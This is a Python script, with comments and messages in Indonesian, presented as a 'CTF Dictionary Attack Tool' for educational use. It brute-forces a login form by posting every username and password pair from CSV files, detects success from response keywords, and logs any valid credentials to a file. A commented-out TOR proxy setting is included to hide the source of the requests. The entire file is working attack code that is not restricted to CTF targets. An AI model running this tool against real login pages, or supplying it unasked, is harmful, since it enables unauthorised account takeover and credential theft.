import csv
import requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
import time
from colorama import Fore, Style, init

# Inisialisasi colorama untuk Windows
init(autoreset=True)

class CTFBruteForce:
    def __init__(self, target_url, username_file, password_file):
        self.target_url = target_url
        self.username_file = username_file
        self.password_file = password_file
        self.session = self.create_session()
        self.found_credentials = []
        
    def create_session(self):
        """Membuat session dengan retry mechanism"""
        session = requests.Session()
        retry = Retry(
            total=3,
            backoff_factor=0.5,
            status_forcelist=[500, 502, 503, 504]
        )
        adapter = HTTPAdapter(max_retries=retry)
        session.mount('http://', adapter)
        session.mount('https://', adapter)
        
        # Konfigurasi untuk TOR (jika menggunakan TOR)
        # Uncomment baris di bawah jika menggunakan TOR Browser
        # session.proxies = {
        #     'http': 'socks5h://127.0.0.1:9150',
        #     'https': 'socks5h://127.0.0.1:9150'
        # }
        
        return session
    
    def load_csv(self, filename):
        """Membaca file CSV dan mengembalikan list nilai"""
        data = []
        try:
            with open(filename, 'r', encoding='utf-8') as file:
                csv_reader = csv.reader(file)
                next(csv_reader, None)  # Skip header jika ada
                for row in csv_reader:
                    if row:  # Pastikan baris tidak kosong
                        data.append(row[0].strip())
            print(f"{Fore.GREEN}[+] Berhasil memuat {len(data)} entries dari {filename}")
            return data
        except FileNotFoundError:
            print(f"{Fore.RED}[!] File tidak ditemukan: {filename}")
            return []
        except Exception as e:
            print(f"{Fore.RED}[!] Error membaca file: {str(e)}")
            return []
    
    def attempt_login(self, username, password):
        """Mencoba login dengan username dan password"""
        # SESUAIKAN dengan struktur form website CTF Anda
        # Contoh ini menggunakan POST request
        
        data = {
            'username': username,
            'password': password
            # Tambahkan field lain jika diperlukan (csrf_token, dll)
        }
        
        headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Content-Type': 'application/x-www-form-urlencoded'
        }
        
        try:
            response = self.session.post(
                self.target_url,
                data=data,
                headers=headers,
                timeout=10,
                allow_redirects=True
            )
            
            # SESUAIKAN kriteria sukses berdasarkan response website
            # Contoh-contoh indikator login berhasil:
            success_indicators = [
                'welcome',
                'dashboard',
                'logout',
                'success',
                'flag{',
                'HTB{',
                'correct'
            ]
            
            fail_indicators = [
                'incorrect',
                'invalid',
                'wrong',
                'failed',
                'error'
            ]
            
            response_text = response.text.lower()
            
            # Cek apakah login berhasil
            if any(indicator in response_text for indicator in success_indicators):
                if not any(indicator in response_text for indicator in fail_indicators):
                    return True, response
            
            # Cek status code
            if response.status_code == 200 and 'login' not in response_text:
                return True, response
                
        except requests.exceptions.RequestException as e:
            print(f"{Fore.YELLOW}[!] Error koneksi: {str(e)}")
            return False, None
        
        return False, None
    
    def start_attack(self, delay=0.5):
        """Memulai dictionary attack"""
        print(f"\n{Fore.CYAN}{'='*60}")
        print(f"{Fore.CYAN}CTF Dictionary Attack Tool")
        print(f"{Fore.CYAN}{'='*60}\n")
        
        print(f"{Fore.YELLOW}[*] Target URL: {self.target_url}")
        print(f"{Fore.YELLOW}[*] Loading credentials...\n")
        
        # Load username dan password dari CSV
        usernames = self.load_csv(self.username_file)
        passwords = self.load_csv(self.password_file)
        
        if not usernames or not passwords:
            print(f"{Fore.RED}[!] Tidak dapat memuat credentials. Keluar...")
            return
        
        total_attempts = len(usernames) * len(passwords)
        current_attempt = 0
        
        print(f"\n{Fore.YELLOW}[*] Total kombinasi: {total_attempts}")
        print(f"{Fore.YELLOW}[*] Memulai serangan...\n")
        
        start_time = time.time()
        
        # Nested loop untuk mencoba semua kombinasi
        for username in usernames:
            for password in passwords:
                current_attempt += 1
                
                # Progress indicator
                if current_attempt % 10 == 0:
                    progress = (current_attempt / total_attempts) * 100
                    print(f"{Fore.CYAN}[*] Progress: {progress:.2f}% ({current_attempt}/{total_attempts})")
                
                print(f"{Fore.WHITE}[{current_attempt}] Trying: {username}:{password}", end='\r')
                
                success, response = self.attempt_login(username, password)
                
                if success:
                    print(f"\n{Fore.GREEN}{'='*60}")
                    print(f"{Fore.GREEN}[+] LOGIN BERHASIL!")
                    print(f"{Fore.GREEN}[+] Username: {username}")
                    print(f"{Fore.GREEN}[+] Password: {password}")
                    print(f"{Fore.GREEN}{'='*60}\n")
                    
                    self.found_credentials.append({
                        'username': username,
                        'password': password,
                        'response_length': len(response.text) if response else 0
                    })
                    
                    # Simpan hasil ke file
                    self.save_results(username, password)
                    
                    # Optional: berhenti setelah menemukan credentials pertama
                    # return
                
                # Delay untuk menghindari rate limiting
                time.sleep(delay)
        
        elapsed_time = time.time() - start_time
        print(f"\n\n{Fore.CYAN}{'='*60}")
        print(f"{Fore.CYAN}Serangan Selesai!")
        print(f"{Fore.CYAN}{'='*60}")
        print(f"{Fore.YELLOW}[*] Total percobaan: {current_attempt}")
        print(f"{Fore.YELLOW}[*] Waktu: {elapsed_time:.2f} detik")
        print(f"{Fore.YELLOW}[*] Credentials ditemukan: {len(self.found_credentials)}")
        
        if self.found_credentials:
            print(f"\n{Fore.GREEN}[+] Valid Credentials:")
            for cred in self.found_credentials:
                print(f"{Fore.GREEN}    - {cred['username']}:{cred['password']}")
    
    def save_results(self, username, password):
        """Menyimpan hasil ke file"""
        try:
            with open('D:\\data\\found_credentials.txt', 'a') as f:
                f.write(f"Username: {username}\n")
                f.write(f"Password: {password}\n")
                f.write(f"Timestamp: {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
                f.write("-" * 40 + "\n")
            print(f"{Fore.GREEN}[+] Hasil disimpan ke found_credentials.txt")
        except Exception as e:
            print(f"{Fore.RED}[!] Error menyimpan hasil: {str(e)}")


def main():
    print(f"{Fore.MAGENTA}")
    print("""
    ╔═══════════════════════════════════════╗
    ║   CTF Dictionary Attack Tool          ║
    ║   For Educational Purposes Only       ║
    ╚═══════════════════════════════════════╝
    """)
    print(Style.RESET_ALL)
    
    # KONFIGURASI - SESUAIKAN DENGAN TARGET CTF ANDA
    TARGET_URL = "http://TARGET_IP:PORT/login"  # Ganti dengan URL target
    USERNAME_FILE = "D:\\data\\Username.csv"
    PASSWORD_FILE = "D:\\data\\Password.csv"
    DELAY = 0.5  # Delay antar request (detik)
    
    print(f"{Fore.YELLOW}[!] PENTING: Pastikan Anda sudah mengkonfigurasi:")
    print(f"{Fore.YELLOW}    1. TARGET_URL pada script")
    print(f"{Fore.YELLOW}    2. Field names pada fungsi attempt_login()")
    print(f"{Fore.YELLOW}    3. Success indicators sesuai response website")
    
    input(f"\n{Fore.CYAN}Tekan ENTER untuk melanjutkan...")
    
    # Inisialisasi dan jalankan attack
    bruteforcer = CTFBruteForce(TARGET_URL, USERNAME_FILE, PASSWORD_FILE)
    bruteforcer.start_attack(delay=DELAY)


if __name__ == "__main__":
    main()
